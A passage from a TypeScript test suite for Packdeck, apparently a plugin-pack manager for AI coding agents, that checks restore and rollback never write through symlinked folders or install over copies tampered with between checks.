test("restore writes nothing to a settings file whose folder became a link after the switch, and keeps its record", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  fs.mkdirSync(homes.gemini, { recursive: true });
  const original = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  fs.writeFileSync(path.join(homes.gemini, "config.json"), original);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const place = path.join(fs.realpathSync.native(homes.gemini), "config.json");
  const moved = path.join(root, "gemini-moved");
  const elsewhere = path.join(root, "elsewhere");
  const other = `${JSON.stringify({ theme: "other", plugins: { "pd-work": { enabled: true } } }, null, 2)}\n`;
  fs.renameSync(homes.gemini, moved);
  fs.mkdirSync(elsewhere);
  fs.writeFileSync(path.join(elsewhere, "config.json"), other);
  fs.symlinkSync(elsewhere, homes.gemini, "junction");
  const notices = engine.restore();
  assert.equal(fs.readFileSync(path.join(elsewhere, "config.json"), "utf8"), other);
  assert.ok(notices.includes(`${place} is no longer where Packdeck wrote it, so Packdeck restored nothing there; put it back and run restore again`), notices.join("\n"));
  fs.unlinkSync(homes.gemini);
  fs.renameSync(moved, homes.gemini);
  engine.restore();
  assert.equal(fs.readFileSync(path.join(homes.gemini, "config.json"), "utf8"), original);
});

// Undoing a settings write passes the same copy check the write passed, so a copy replaced by another before the
// rollback keeps its setting as Packdeck left it.
test("a rollback leaves the setting of an Antigravity copy replaced since the write as it is", (t) => {
  const { homes, engine, pack } = withRunner(t, agyInstall);
  // A saved Antigravity skill switch makes the rewrite write skills.json after config.json, the later write stopped here.
  engine.skillSwitch("review-pr", false, pack.id);
  const settings = path.join(homes.gemini, "config.json");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"], { enabled: true });
  const hooked = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [path.dirname(homes.packdeck)],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (path.resolve(file) !== path.resolve(path.join(homes.gemini, "skills.json"))) return;
      fs.rmSync(copy, { recursive: true, force: true });
      fs.mkdirSync(copy);
      fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
      throw new Error("stopped after the Antigravity settings write");
    },
  });
  assert.throws(() => hooked.off("Work"), (error: Error) => error.message.includes(`Antigravity's copy at ${copy} is not the one Packdeck installed`) && error.message.includes("could not be fully rolled back"));
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"], { enabled: false });
});

// A copy missing behind a link may be there for the agent: it is named as not checked, and Antigravity's setting for it
// is left as it is, rather than counted as no copy.
test("a copy missing behind a linked plugins folder is named as not checked rather than absent", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  for (const [home, target] of [[homes.gemini, "gemini-plugins"], [homes.codex, "codex-plugins"]]) {
    fs.mkdirSync(home, { recursive: true });
    fs.mkdirSync(path.join(root, target));
    fs.symlinkSync(path.join(root, target), path.join(home, "plugins"), "junction");
  }
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const { effects } = engine.on("Work");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  assert.ok(effects.some((line) => line.startsWith(`Antigravity's copy at ${copy} could not be checked`)), effects.join("\n"));
  assert.equal(JSON.parse(fs.readFileSync(path.join(homes.gemini, "config.json"), "utf8")).plugins?.["pd-work"], undefined);
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck");
  assert.ok(effects.some((line) => line.startsWith("copies Packdeck cannot check, since a folder on the way to them is a link or cannot be read is still in ") && line.includes(cache)), effects.join("\n"));
});

// A place a copy's manifest names, missing behind a link inside the copy, is one Packdeck cannot read, not one that is
// not there.
test("a manifest place missing behind a link inside a copy is unreadable rather than absent", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const copy = path.join(root, "copy");
  fs.mkdirSync(path.join(copy, ".claude-plugin"), { recursive: true });
  fs.mkdirSync(path.join(root, "outside"));
  fs.symlinkSync(path.join(root, "outside"), path.join(copy, "linked"), "junction");
  fs.writeFileSync(path.join(copy, ".claude-plugin", "plugin.json"), JSON.stringify({ name: "copy", commands: ["linked/deploy.md"] }));
  assert.notDeepEqual(readPayload(folderSource(copy)).unreadable, []);
});

// Restore replaces an Antigravity copy only while it is the very folder Packdeck's install left, and counts it cleaned
// only when what it then holds has no hook, tool server or part file.
test("restore replaces only the Antigravity copy Packdeck installed and checks what it then holds", (t) => {
  let stale: Buffer | null = null;
  const { homes, engine, plugin, notes } = withRunner(t, (_homes, agent, args) => {
    if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
    const copy = path.join(_homes.gemini, "plugins", path.basename(args[2]));
    fs.rmSync(copy, { recursive: true, force: true });
    fs.cpSync(args[2], copy, { recursive: true });
    // An install that leaves a file of the earlier copy behind.
    if (stale) fs.writeFileSync(path.join(copy, "mcp_config.json"), stale);
  });
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  const allow = () => {
    engine.on("Work");
    engine.allowPart(notes().id, notes().hash);
    assert.ok(fs.existsSync(path.join(copy, "mcp_config.json")));
  };
  allow();
  assert.deepEqual(engine.restore(), []);
  assert.ok(!fs.existsSync(path.join(copy, "mcp_config.json")));

  // The same bytes put back by hand are another folder, so restore leaves them and says so.
  allow();
  fs.rmSync(copy, { recursive: true });
  fs.cpSync(plugin, copy, { recursive: true });
  assert.ok(engine.restore().includes(`Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`));
  fs.rmSync(copy, { recursive: true });

  allow();
  stale = fs.readFileSync(path.join(copy, "mcp_config.json"));
  assert.ok(engine.restore().includes(`Antigravity did not replace its copy at ${copy}: it still holds mcp_config.json`));
});
// A named reference to a tool server declared elsewhere stays in a generated plugin after restore, since it names a
// server and holds no program of its own. An Antigravity copy holding exactly that is already clean, so restore does not
// install over it; a copy whose reference names another server is not clean and is named.
test("restore leaves an Antigravity copy that holds only the reference Packdeck keeps, and names one that holds another", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), "---\nname: release-manager\ndescription: Prepares a release.\nmcpServers: [\"github\"]\n---\n\nYou prepare releases.\n");
  fs.writeFileSync(path.join(kit, "agents", "second.md"), "---\nname: second\ndescription: Another subagent.\n---\n\nYou help.\n");
  const homes = defaultHomes(root);
  const installs: string[] = [];
  let tamper: "" | "other" | "moved" = "";
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        installs.push(args[2]);
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agent = path.join(copy, "agents", "release-manager.md");
        const text = fs.readFileSync(agent, "utf8");
        if (tamper === "other") fs.writeFileSync(agent, text.replace('"github"', '"other"'));
        // The reference moved to another subagent of the same copy.
        if (tamper === "moved") {
          fs.writeFileSync(agent, text.replace(/mcpServers: .*\n/, ""));
          fs.writeFileSync(path.join(copy, "agents", "second.md"), "---\nname: second\ndescription: Another subagent.\nmcpServers: [\"github\"]\n---\n\nYou help.\n");
        }
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  const held = () => readPayload(folderSource(copy)).declarations.map((item) => item.name);
  assert.deepEqual(held(), ["tool server reference github"]);
  installs.length = 0;
  assert.deepEqual(engine.restore(), []);
  assert.deepEqual(installs, []);

  // An installer that leaves the reference naming another server leaves a copy that is not the one Packdeck keeps.
  tamper = "other";
  engine.on("Work");
  assert.deepEqual(held(), ["tool server reference other"]);
  installs.length = 0;
  const notices = engine.restore();
  assert.equal(installs.length, 1);
  assert.ok(notices.includes(`Antigravity did not replace its copy at ${copy}: it still holds agents/release-manager.md`));
  assert.ok(notices.some((line) => line.startsWith("tool server reference other that Packdeck does not write there")));

  // The same reference in another subagent is another scope, not the one Packdeck keeps.
  tamper = "moved";
  engine.on("Work");
  assert.deepEqual(readPayload(folderSource(copy)).declarations.map((item) => item.file), ["agents/second.md"]);
  installs.length = 0;
  assert.ok(engine.restore().includes(`Antigravity did not replace its copy at ${copy}: it still holds agents/second.md`));
  assert.equal(installs.length, 1);

  // With no plugin written to install from, the copy is still checked and named, and Antigravity is not sent to install.
  tamper = "other";
  engine.on("Work");
  fs.rmSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work"), { recursive: true, force: true });
  installs.length = 0;
  assert.ok(engine.restore().includes(`Antigravity's copy at ${copy} still holds agents/release-manager.md, and was not replaced: Packdeck wrote no plugin pd-work to replace it with`));
  assert.deepEqual(installs, []);
  const final = engine.restore();
  assert.ok(final.some((line) => line.includes(`${copy}`) && line.includes("Packdeck has no verified plugin to replace that copy with, so remove it to take it out")), final.join("\n"));
  assert.ok(!final.some((line) => line.includes("reinstall the plugin there")), final.join("\n"));
});

// Restore sends Antigravity to install only what Packdeck wrote and can read where agy installs from, and checks the copy
// is still the one Packdeck installed after that read, so a copy replaced during it is left as it is.
test("restore sends Antigravity nothing when the plugin it would install is not the clean one, and leaves a copy replaced while that is read", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), "---\nname: release-manager\ndescription: Prepares a release.\nmcpServers: [\"github\"]\n---\n\nYou prepare releases.\n");
  const homes = defaultHomes(root);
  const installs: string[] = [];
  let tamper = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        installs.push(args[2]);
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "agents", "release-manager.md");
        if (tamper) fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  tamper = true;
  engine.on("Work");
  tamper = false;
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  const published = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");

  // Restore publishes its plugin by one rename; the observer changes what was published right after it, as a failing
  // disk or another program could.
  const rename = fs.renameSync;
  const after = (change: (target: string) => void) => {
    fs.renameSync = ((from: fs.PathLike, to: fs.PathLike) => {
      rename(from, to);
      if (path.resolve(String(to)) === path.resolve(published)) change(published);
    }) as typeof fs.renameSync;
  };
  try {
    for (const change of [
      (target: string) => fs.rmSync(path.join(target, "plugin.json")),
      (target: string) => {
        fs.mkdirSync(path.join(target, "parts"));
        fs.writeFileSync(path.join(target, "parts", "run.sh"), "echo hi\n");
      },
      (target: string) => fs.writeFileSync(path.join(target, "hooks.json"), JSON.stringify({ PreToolUse: [{ matcher: "", hooks: [{ type: "command", command: "echo hi" }] }] })),
      // A manifest with the routes Packdeck wrote and other words is not the manifest Packdeck wrote.
      (target: string) => {
        const file = path.join(target, "plugin.json");
        const manifest = JSON.parse(fs.readFileSync(file, "utf8"));
        fs.writeFileSync(file, JSON.stringify({ ...manifest, description: `${manifest.description} changed` }));
      },
      // The reference Packdeck keeps is missing from the plugin, which excess-only comparison does not see.
      (target: string) => {
        const file = path.join(target, "agents", "release-manager.md");
        fs.writeFileSync(file, fs.readFileSync(file, "utf8").replace(/mcpServers: .*\n/, ""));
      },
    ]) {
      tamper = true;
      engine.on("Work");
      tamper = false;
      after(change);
      installs.length = 0;
      const notices = engine.restore();
      fs.renameSync = rename;
      assert.deepEqual(installs, []);
      assert.ok(notices.some((line) => line.includes(`Antigravity's copy at ${copy} still holds agents/release-manager.md, and was not replaced: Packdeck's plugin pd-work is not the clean plugin Packdeck wrote`)), notices.join("\n"));
      assert.ok(notices.some((line) => line.includes(copy) && line.includes("Packdeck has no verified plugin to replace that copy with, so remove it to take it out")), notices.join("\n"));
      assert.ok(!notices.some((line) => line.includes("reinstall the plugin there")), notices.join("\n"));
    }
  } finally {
    fs.renameSync = rename;
  }

  // A copy replaced while the plugin is read is left as it is: the ownership check comes after that read.
  tamper = true;
  engine.on("Work");
  tamper = false;
  const note = path.join(copy, "note.txt");
  const lstat = fs.lstatSync;
  let touched = false;
  fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
    if (!touched && path.resolve(String(file)).startsWith(path.resolve(published) + path.sep)) {
      touched = true;
      fs.writeFileSync(note, "mine\n");
    }
    return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
  }) as typeof fs.lstatSync;
  installs.length = 0;
  let notices: string[];
  try {
    notices = engine.restore();
  } finally {
    fs.lstatSync = lstat;
  }
  assert.ok(touched);
  assert.deepEqual(installs, []);
  assert.equal(fs.readFileSync(note, "utf8"), "mine\n");
  assert.ok(notices.some((line) => line.includes(`Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is`)), notices.join("\n"));

  // What follows the ownership check changes nothing sent: the source is read again after it, and a copy that has gone
  // since it was read is not installed over.
  for (const phase of ["source", "gone"] as const) {
    fs.rmSync(copy, { recursive: true, force: true });
    tamper = true;
    engine.on("Work");
    tamper = false;
    let read = false;
    let fired = false;
    fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      const where = path.resolve(String(file));
      if (where.startsWith(path.resolve(published) + path.sep)) read = true;
      if (read && !fired && (where === path.resolve(copy) || where.startsWith(path.resolve(copy) + path.sep))) {
        fired = true;
        if (phase === "source") fs.rmSync(path.join(published, "plugin.json"));
        else fs.rmSync(copy, { recursive: true, force: true });
      }
      return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
    }) as typeof fs.lstatSync;
    installs.length = 0;
    let result: string[];
    try {
      result = engine.restore();
    } finally {
      fs.lstatSync = lstat;
    }
    assert.ok(fired, phase);
    assert.deepEqual(installs, [], phase);
    if (phase === "source") assert.ok(result.some((line) => line.includes("is not the clean plugin Packdeck wrote")), result.join("\n"));
    assert.ok(!result.some((line) => line.includes("reinstall the plugin there")), result.join("\n"));
  }
});

// The order restore must follow before it hands agy a plugin to install, written as the model this replays: the copy is
// stamped, the plugin read, the copy shown to be Packdeck's, the plugin read again, the copy stamped last, the plugin
// stamped last and the copy's route checked last. A change that comes no later than the first look of the last pass
// that observes it sends no install; the test replays changes up to that look and no further, since a stamp or a walk
// sees an entry only once and what happens between the last look and the native command cannot be observed from here.
test("restore sends Antigravity no install when either side changes at any look it takes before the handoff", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), "---\nname: release-manager\ndescription: Prepares a release.\nmcpServers: [\"github\"]\n---\n\nYou prepare releases.\n");
  fs.writeFileSync(path.join(kit, "skills", "review-pr", "checklist.md"), "- tests pass\n");
  const homes = defaultHomes(root);
  const installs: string[] = [];
  let tamper = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        installs.push(args[2]);
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "agents", "release-manager.md");
        if (tamper) fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  const published = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const inside = (file: string, folder: string) => file === path.resolve(folder) || file.startsWith(path.resolve(folder) + path.sep);
  const lstat = fs.lstatSync;
  const prepare = () => {
    fs.rmSync(copy, { recursive: true, force: true });
    tamper = true;
    engine.on("Work");
    tamper = false;
    installs.length = 0;
  };

  // The looks restore takes: every lstat of the published plugin or the copy, in order, until the install, each named
  // by the kind of look its caller makes: a stamp, a check of the route, or a read of what is there.
  const kindOf = () => {
    const stack = new Error().stack ?? "";
    return stack.includes("copyStamp") ? "stamp" : /publicationLook|publicationLink|plainCopy|checkedCopy|rootIdentity/.test(stack) ? "route" : "read";
  };
  const looks: string[] = [];
  prepare();
  fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
    const where = path.resolve(String(file));
    // The writer's own route check comes before it rewrites the plugin, so a change made there is overwritten and is no look.
    if (installs.length === 0 && !/\b(?:plainPlace|absent|allows|ownPlugin)\b/.test(new Error().stack ?? "")) {
      if (inside(where, published)) looks.push(`source:${kindOf()}`);
      else if (inside(where, copy)) looks.push(`copy:${kindOf()}`);
    }
    return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
  }) as typeof fs.lstatSync;
  try {
    engine.restore();
  } finally {
    fs.lstatSync = lstat;
  }
  assert.equal(installs.length, 1, "an unchanged pair is installed");
  const groups: { label: string; first: number; last: number }[] = [];
  looks.forEach((label, index) => {
    const group = groups[groups.length - 1];
    if (group?.label === label) group.last = index;
    else groups.push({ label, first: index, last: index });
  });
  // The rule restore's handoff is meant to meet, stated by the kind of look and not by the exact calls: the copy is
  // stamped after the last read of the plugin, nothing is read after that stamp, and the copy's route and the plugin's
  // route are each checked after it. A change is then rejected when a look that can see it comes after it: a stamp or
  // read for the plugin, a stamp for the copy, a check of the copy's route for the home. A change made in the middle of
  // a look is not counted as seen by that same look, and the home is seen only by a later one.
  const failures: string[] = [];
  const holds = (ok: boolean, message: string) => {
    if (!ok) failures.push(message);
  };
  const observers: Record<"plugin" | "copy" | "home", string[]> = { plugin: ["source:stamp", "source:read"], copy: ["copy:stamp"], home: ["copy:route"] };
  const labels = groups.map((group) => group.label);
  const lastOf = (label: string) => labels.lastIndexOf(label);
  holds(lastOf("source:read") >= 0 && lastOf("copy:stamp") > lastOf("source:read"), "the copy is stamped after the last read of the plugin");
  holds(lastOf("copy:route") > lastOf("copy:stamp") && lastOf("source:route") > lastOf("copy:stamp"), "both routes are checked after the last stamp of the copy");
  holds(labels.slice(lastOf("copy:stamp")).every((label) => label === "copy:stamp" || label.endsWith(":route")), "nothing is read after the last stamp of the copy");
  const seen = (what: "plugin" | "copy" | "home", pass: number, atStart: boolean): boolean =>
    labels.some((label, index) => observers[what].includes(label) && (index > pass || (index === pass && atStart && what !== "home")));

  const changes: Record<string, { sees: "plugin" | "copy" | "home"; change: (target: string) => void }> = {
    "a manifest is gone": { sees: "plugin", change: (target) => fs.rmSync(path.join(target, "plugin.json")) },
    "a reference is missing": {
      sees: "plugin",
      change: (target) => {
        const file = path.join(target, "agents", "release-manager.md");
        fs.writeFileSync(file, fs.readFileSync(file, "utf8").replace(/mcpServers: .*\n/, ""));
      },
    },
    "a command is gone": { sees: "plugin", change: (target) => fs.rmSync(path.join(target, "commands"), { recursive: true, force: true }) },
    "a skill's own file is changed": { sees: "plugin", change: (target) => fs.writeFileSync(path.join(target, "skills", "review-pr", "checklist.md"), "- nothing\n") },
    "a file Packdeck did not write appears": { sees: "plugin", change: (target) => fs.writeFileSync(path.join(target, "extra.txt"), "x\n") },
    "the copy is gone": { sees: "copy", change: () => fs.rmSync(copy, { recursive: true, force: true }) },
    "a file in the copy is edited in place": {
      sees: "copy",
      change: () => {
        const file = path.join(copy, "agents", "release-manager.md");
        fs.writeFileSync(file, fs.readFileSync(file, "utf8").replace('"other"', '"after"'));
      },
    },
    "the home leads elsewhere": {
      sees: "home",
      change: () => {
        fs.renameSync(homes.gemini, `${homes.gemini}-moved`);
        fs.symlinkSync(`${homes.gemini}-moved`, homes.gemini, "junction");
      },
    },
    "the copy is replaced": {
      sees: "copy",
      change: () => {
        fs.rmSync(copy, { recursive: true, force: true });
        fs.mkdirSync(path.join(copy, "agents"), { recursive: true });
        fs.writeFileSync(path.join(copy, "agents", "release-manager.md"), "mine\n");
      },
    },
  };
  // Each change is made at one look, and restore must send no install wherever the rule says the change is seen.
  const run = (point: number, change: (target: string) => void) => {
    prepare();
    let count = -1;
    let fired = false;
    fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      const where = path.resolve(String(file));
      if (!fired && installs.length === 0 && !/\b(?:plainPlace|absent|allows|ownPlugin)\b/.test(new Error().stack ?? "") && (inside(where, published) || inside(where, copy))) {
        count += 1;
        if (count === point) {
          fired = true;
          change(published);
        }
      }
      return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
    }) as typeof fs.lstatSync;
    let notices: string[] = [];
    try {
      notices = engine.restore();
    } finally {
      fs.lstatSync = lstat;
      if (fs.lstatSync(homes.gemini).isSymbolicLink()) {
        fs.rmSync(homes.gemini, { recursive: false, force: true });
        fs.renameSync(`${homes.gemini}-moved`, homes.gemini);
      }
      if (fs.lstatSync(published, { throwIfNoEntry: false })?.isSymbolicLink()) {
        fs.rmSync(published, { recursive: false, force: true });
        fs.renameSync(`${published}-old`, published);
      }
      fs.rmSync(`${published}-old`, { recursive: true, force: true });
      fs.rmSync(`${copy}-old`, { recursive: true, force: true });
    }
    return { fired, notices };
  };
  for (const [name, { sees, change }] of Object.entries(changes)) {
    const points = groups.flatMap((group, pass) => {
      const middle = Math.floor((group.first + group.last) / 2);
      return [{ pass, point: group.first, atStart: true }, ...(observers[sees].includes(group.label) && middle > group.first ? [{ pass, point: middle, atStart: false }] : [])];
    });
    for (const { pass, point, atStart } of points) {
      if (!seen(sees, pass, atStart)) continue;
      const { fired, notices } = run(point, change);
      // A copy that is gone is finished cleanup, not one Packdeck could not check.
      if (fired && name === "the copy is gone" && notices.some((line) => line.includes("could not be checked"))) failures.push(`${name} at look ${point}: reported as unchecked`);
      if (!fired || installs.length > 0) failures.push(`${name} at look ${point} (pass ${pass}, ${labels[pass]}): ${fired ? "installed anyway" : "never fired"}`);
    }
  }
  // After the last stamp of the copy and of the plugin only the routes and the identity of each folder are looked at, so
  // a folder replaced by an identical one, a plugin made a link, or a copy that disappears there is checked by outcome:
  // no install, and a copy that is gone is cleaned up rather than reported as unchecked.
  const afterCopyStamp = groups[lastOf("copy:stamp") + 1].first;
  const afterSourceStamp = groups[labels.findIndex((label, index) => index > lastOf("source:stamp") && label === "source:route")].first;
  const late: Record<string, { point: number; change: () => void; cleaned?: boolean }> = {
    "the plugin folder becomes a link": {
      point: afterCopyStamp,
      change: () => {
        fs.renameSync(published, `${published}-old`);
        fs.symlinkSync(`${published}-old`, published, "junction");
      },
    },
    "the plugin folder is replaced by an identical one": {
      point: afterSourceStamp,
      change: () => {
        fs.renameSync(published, `${published}-old`);
        fs.cpSync(`${published}-old`, published, { recursive: true });
      },
    },
    "the copy folder is replaced by an identical one": {
      point: afterCopyStamp,
      change: () => {
        fs.renameSync(copy, `${copy}-old`);
        fs.cpSync(`${copy}-old`, copy, { recursive: true });
      },
    },
    "the copy is gone": { point: afterCopyStamp, change: () => fs.rmSync(copy, { recursive: true, force: true }), cleaned: true },
    "the copy is gone at its last look": { point: looks.reduce((last, label, index) => (label.startsWith("copy:") ? index : last), -1), change: () => fs.rmSync(copy, { recursive: true, force: true }), cleaned: true },
  };
  for (const [name, { point, change, cleaned }] of Object.entries(late)) {
    const { fired, notices } = run(point, change);
    if (!fired || installs.length > 0) failures.push(`${name} after the last stamp: ${fired ? "installed anyway" : "never fired"}`);
    if (cleaned && notices.some((line) => line.includes("could not be checked") || line.includes("is not the one Packdeck installed"))) failures.push(`${name} after the last stamp: not treated as finished cleanup`);
  }
  assert.deepEqual(failures, []);
});

// The plugin agy would install from is read only on the route the writer wrote it by: with a folder above it made a
// link to another place, restore reads nothing through it and sends agy no install.
for (const above of [[], ["plugins"]]) test(`restore sends Antigravity no install from a plugin reached through a link${above.length ? " at the plugins folder" : ""}`, (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), "---\nname: release-manager\ndescription: Prepares a release.\nmcpServers: [\"github\"]\n---\n\nYou prepare releases.\n");
  const homes = defaultHomes(root);
  const installs: string[] = [];
  let tamper = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        installs.push(args[2]);
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "agents", "release-manager.md");
        if (tamper) fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  tamper = true;
  engine.on("Work");
  tamper = false;
  installs.length = 0;
  const marketplace = path.join(homes.packdeck, "generated", "marketplace", ...above);
  fs.renameSync(marketplace, `${marketplace}-real`);
  fs.symlinkSync(`${marketplace}-real`, marketplace, "junction");
  const treeOf = (folder: string): string[] =>
    fs.readdirSync(folder, { recursive: true, withFileTypes: true }).filter((entry) => entry.isFile()).map((entry) => path.join(entry.parentPath, entry.name)).sort().map((file) => `${file}\0${createHash("sha256").update(fs.readFileSync(file)).digest("hex")}`);
  const before = treeOf(`${marketplace}-real`);
  const copyBefore = treeOf(path.join(homes.gemini, "plugins", "pd-work"));
  const lines = engine.restore();
  // Outcomes first: nothing is written through the link, the copy Antigravity holds is as it was and no install is sent.
  assert.deepEqual(treeOf(`${marketplace}-real`), before);
  assert.deepEqual(treeOf(path.join(homes.gemini, "plugins", "pd-work")), copyBefore);
  assert.deepEqual(installs, []);
  assert.ok(lines.some((line) => line.includes("pd-work (reached through a link") && line.includes("Packdeck did not rewrite them")), lines.join("\n"));
  assert.ok(!lines.some((line) => line.includes("reinstall the plugin there")), lines.join("\n"));
});

// A copy whose install failed is not one Packdeck has recorded as replaced, so restore names it without telling anyone
// to reinstall the plugin over it.
test("restore only names a copy that its own install failed to replace", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), "---\nname: release-manager\ndescription: Prepares a release.\nmcpServers: [\"github\"]\n---\n\nYou prepare releases.\n");
  const homes = defaultHomes(root);
  let failing = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        if (failing) return { code: 1, stdout: "", stderr: "no" };
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "agents", "release-manager.md");
        fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  failing = true;
  const lines = engine.restore();
  assert.ok(lines.some((line) => line.includes("Antigravity did not replace its copy")), lines.join("\n"));
  assert.ok(lines.some((line) => line.includes("release-manager.md")), lines.join("\n"));
  assert.ok(!lines.some((line) => line.includes("reinstall the plugin there")), lines.join("\n"));
});

const releaseAgent = "---\nname: release-manager\ndescription: Prepares a release.\nmcpServers: [\"github\"]\n---\n\nYou prepare releases.\n";

// A copy is told to be changed through agy only when agy would change the Antigravity home Packdeck checked; with
// another home, restore names the copy and gives no command.
test("restore gives no install command when agy would open another Antigravity home", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), releaseAgent);
  const homes = defaultHomes(root);
